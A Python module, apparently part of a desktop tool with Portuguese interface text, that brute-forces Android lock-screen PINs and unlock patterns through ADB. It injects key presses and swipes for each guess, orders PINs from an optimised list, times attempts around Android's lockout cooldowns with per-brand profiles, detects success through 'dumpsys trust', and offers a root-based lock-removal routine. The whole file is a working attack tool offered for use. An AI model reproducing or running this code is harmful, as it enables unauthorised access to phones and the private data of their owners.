import os
import queue
import re
import sys
import threading
import time
from dataclasses import dataclass, field
from typing import Callable, List, Optional

from .adb_manager import AdbManager, DeviceInfo
from .patterns import PATTERN_SET, pattern_to_points


def resource_path(relative: str) -> str:
    if getattr(sys, "frozen", False):
        base = getattr(sys, "_MEIPASS", os.path.dirname(sys.executable))
        alt = os.path.dirname(sys.executable)
        for b in (base, alt, os.path.dirname(base)):
            p = os.path.join(b, relative)
            if os.path.isfile(p):
                return p
        return os.path.join(base, relative)
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    return os.path.join(root, relative)


@dataclass
class Progress:
    attempts: int = 0
    total: int = 0
    current: str = ""
    cooldown_remaining: float = 0.0
    elapsed: float = 0.0
    status: str = ""


@dataclass
class CrackResult:
    success: bool = False
    pin: Optional[str] = None
    message: str = ""
    attempts: int = 0


@dataclass
class Profile:
    name: str = "Padrao"
    delay_between_keys: float = 0.25
    delay_before_each_pin: float = 0.25
    cooldown_after_attempts: int = 5
    cooldown_seconds: int = 30
    cooldown_seconds_late: int = 60
    late_attempt_threshold: int = 41
    keys_before_start: str = "enter"


PROFILES = {
    "Padrao": Profile("Padrao"),
    "Samsung": Profile("Samsung", delay_between_keys=0.35, cooldown_after_attempts=5, cooldown_seconds=30),
    "Xiaomi": Profile("Xiaomi", delay_between_keys=0.3, cooldown_after_attempts=5, cooldown_seconds=30),
    "Motorola": Profile("Motorola", delay_between_keys=0.25, cooldown_after_attempts=5, cooldown_seconds=30),
}


def load_pin_list(length: int) -> List[str]:
    path = resource_path(f"optimised-pin-length-{length}.txt")
    pins: List[str] = []
    if os.path.isfile(path):
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                p = line.strip()
                if len(p) == length and p.isdigit():
                    pins.append(p)
    if not pins:
        pins = [str(i).zfill(length) for i in range(10 ** length)]
    seen = set()
    ordered: List[str] = []
    for p in pins:
        if p not in seen:
            seen.add(p)
            ordered.append(p)
    for i in range(10 ** length):
        p = str(i).zfill(length)
        if p not in seen:
            ordered.append(p)
    return ordered


class Cracker:
    def __init__(self, adb: AdbManager):
        self.adb = adb
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self.events: "queue.Queue" = queue.Queue()
        self.progress = Progress()
        self.result: Optional[CrackResult] = None

    @property
    def running(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    def _emit(self, kind: str, message: str):
        self.events.put((kind, message))

    def start_pin(self, device: DeviceInfo, length: int, profile: Profile, pins: Optional[List[str]] = None):
        items = pins if pins else load_pin_list(length)
        return self._start(device, items, profile, mode="pin")

    def start_pattern(self, device: DeviceInfo, profile: Profile):
        return self._start(device, list(PATTERN_SET), profile, mode="pattern")

    def _start(self, device: DeviceInfo, items: List[str], profile: Profile, mode: str):
        if self.running:
            return False
        self._stop.clear()
        self.result = None
        self.progress = Progress(total=len(items), status="iniciar")
        self.events = queue.Queue()
        self._thread = threading.Thread(
            target=self._run, args=(device, items, profile, mode), daemon=True
        )
        self._thread.start()
        return True

    def stop(self):
        self._stop.set()

    def _cooldown_for(self, attempts: int, profile: Profile) -> float:
        if attempts < profile.cooldown_after_attempts:
            return 0.0
        if attempts < 11:
            return float(profile.cooldown_seconds) if attempts % profile.cooldown_after_attempts == 0 else 0.0
        if attempts < profile.late_attempt_threshold:
            return float(profile.cooldown_seconds)
        return float(profile.cooldown_seconds_late)

    def _run(self, device: DeviceInfo, items: List[str], profile: Profile, mode: str):
        serial = device.serial
        started = time.time()
        attempts = 0
        fail_count = 0
        locked_streak = 0

        self._emit("info", f"A preparar ({mode}) em {device.brand} {device.model}...")
        self.adb.wake(serial)
        time.sleep(1.0)

        if mode == "pin":
            self.adb.dismiss_keyguard(serial)
            time.sleep(0.5)

        i = 0
        while i < len(items) and not self._stop.is_set():
            item = items[i]

            if not self.adb.is_authorized_shell(serial):
                self._emit("warn", "Telemóvel desconectado ou não autorizado - a aguardar...")
                self.progress.status = "aguardar ligacao"
                waited = 0
                while not self._stop.is_set() and waited < 3600:
                    time.sleep(2)
                    waited += 2
                    devs = self.adb.list_devices()
                    match = next((d for d in devs if d.serial == serial), None)
                    if match and match.state == "device":
                        self._emit("info", "Telemóvel reconectado. A retomar...")
                        self.adb.wake(serial)
                        time.sleep(1)
                        break
                else:
                    if self._stop.is_set():
                        break
                    self.result = CrackResult(False, None, "Telemóvel não voltou a ligar.", attempts)
                    self._emit("error", self.result.message)
                    return
                continue

            cd = self._cooldown_for(attempts, profile)
            if cd > 0 and attempts > 0:
                self.progress.status = f"cooldown {int(cd)}s"
                self._emit("info", f"Espera de {int(cd)}s (bloqueio Android apos {attempts} tentativas)...")
                end = time.time() + cd
                while time.time() < end and not self._stop.is_set():
                    self.progress.cooldown_remaining = max(0.0, end - time.time())
                    remaining = int(end - time.time())
                    if remaining > 0 and remaining % 5 == 0:
                        try:
                            self.adb.wake(serial) if remaining % 10 == 0 else None
                        except Exception:
                            pass
                        time.sleep(1)
                    else:
                        time.sleep(0.5)
                self.progress.cooldown_remaining = 0.0
                if self._stop.is_set():
                    break
                self.adb.wake(serial)
                time.sleep(0.5)
                if mode == "pin":
                    self.adb.dismiss_keyguard(serial)
                    time.sleep(0.3)

            self.progress.status = "a tentar"
            self.progress.current = item
            self.progress.attempts = attempts
            self.progress.elapsed = time.time() - started
            self.progress.total = len(items)

            if mode == "pin":
                ok = self._try_pin(serial, item, profile)
            else:
                ok = self._try_pattern(serial, item)

            attempts += 1
            self.progress.attempts = attempts

            if not ok:
                fail_count += 1
                self._emit("warn", f"Falha ao enviar tentativa {attempts} ({item})")
                if fail_count >= 15:
                    self.result = CrackResult(False, None, "Demasiados erros de comunicação ADB.", attempts)
                    self._emit("error", self.result.message)
                    return
                time.sleep(1)
                continue
            fail_count = 0

            self._emit("try", f"Tentativa {attempts}/{len(items)}: {item}")
            time.sleep(profile.delay_between_keys)

            state = self.adb.keyguard_state(serial)
            if state is False:
                time.sleep(0.7)
                state2 = self.adb.keyguard_state(serial)
                _, trust = self.adb.shell(serial, "dumpsys trust")
                unlocked = state2 is False and "deviceLocked=0" in trust
                if unlocked:
                    self.result = CrackResult(True, item, f"Desbloqueado! PIN/Padrão: {item}", attempts)
                    self.progress.status = "sucesso"
                    self._emit("success", self.result.message)
                    return
                state = state2
            if state is True:
                locked_streak = 0
            else:
                locked_streak += 1

            i += 1

        if self._stop.is_set():
            self.result = CrackResult(False, None, "Parado pelo utilizador.", attempts)
            self.progress.status = "parado"
            self._emit("warn", self.result.message)
        else:
            self.result = CrackResult(False, None, "Lista esgotada sem sucesso.", attempts)
            self.progress.status = "terminado"
            self._emit("error", self.result.message)

    def _bouncer_visible(self, serial: str) -> bool:
        code, _ = self.adb.shell(serial, "uiautomator dump /sdcard/_ui.xml")
        if code != 0:
            return False
        code, out = self.adb.shell(serial, "cat /sdcard/_ui.xml")
        self.adb.shell(serial, "rm /sdcard/_ui.xml")
        if not out:
            return False
        return ("keyguard_pin" in out or "lock_digital_view" in out
                or "keyguard_password_view" in out or "keyguard_pattern_view" in out
                or "SimpleSixLockView" in out)

    def _show_pin_pad(self, serial: str):
        w, h = self.adb.screen_size(serial)
        x = w // 2
        for i in range(4):
            if self._bouncer_visible(serial):
                return True
            y_start = int(h * (0.99 - 0.0 * i))
            self.adb.swipe(serial, x, y_start, x, int(h * 0.46), 150)
            time.sleep(0.55)
        return self._bouncer_visible(serial)

    def _try_pin(self, serial: str, pin: str, profile: Profile) -> bool:
        self.adb.keyevent(serial, 4)  # BACK - fecha popups/erros
        time.sleep(0.12)
        self.adb.keyevent(serial, 224)  # wake
        time.sleep(0.35)
        if not self._show_pin_pad(serial):
            return False
        for ch in pin:
            if not ch.isdigit():
                continue
            code, _ = self.adb.keyevent(serial, 7 + int(ch))  # KEYCODE_0=7 ... KEYCODE_9=16
            if code != 0:
                return False
            time.sleep(0.12)
        time.sleep(profile.delay_before_each_pin)
        code, _ = self.adb.keyevent(serial, 66)  # ENTER
        return code == 0

    def _try_pattern(self, serial: str, pattern: str) -> bool:
        self.adb.keyevent(serial, 224)
        time.sleep(0.2)
        w, h = self.adb.screen_size(serial)
        pts = pattern_to_points(pattern, w, h)
        if len(pts) < 2:
            return False
        x0, y0 = pts[0]
        code, _ = self.adb.motionevent(serial, "DOWN", x0, y0)
        if code != 0:
            code, _ = self.adb.swipe(serial, pts[0][0], pts[0][1], pts[-1][0], pts[-1][1], 400)
            return code == 0
        time.sleep(0.05)
        for x, y in pts[1:]:
            self.adb.motionevent(serial, "MOVE", x, y)
            time.sleep(0.05)
        self.adb.motionevent(serial, "UP", pts[-1][0], pts[-1][1])
        return True

    def remove_lock_via_root(self, device: DeviceInfo) -> CrackResult:
        ok, msg = self.adb.remove_lock_root(device.serial)
        if ok:
            self._emit("success", msg + " (vai reiniciar sem senha)")
            return CrackResult(True, None, msg)
        self._emit("error", "Remoção root falhou: " + msg)
        return CrackResult(False, None, msg)

    def drain_events(self) -> List[tuple]:
        out = []
        try:
            while True:
                out.append(self.events.get_nowait())
        except queue.Empty:
            pass
        return out
